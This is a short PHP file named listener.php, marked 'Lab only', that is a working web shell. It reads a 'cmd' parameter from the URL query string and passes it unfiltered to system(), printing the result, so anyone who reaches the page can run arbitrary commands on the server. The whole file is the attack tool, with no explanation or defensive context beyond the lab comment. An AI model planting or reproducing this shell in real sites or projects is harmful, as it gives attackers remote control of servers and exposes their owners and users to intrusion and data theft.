<?php
// listener.php - Lab only
if(isset($_GET['cmd'])){
    echo "<pre>";
    system($_GET['cmd']); // Executes command
    echo "</pre>";
}
?>
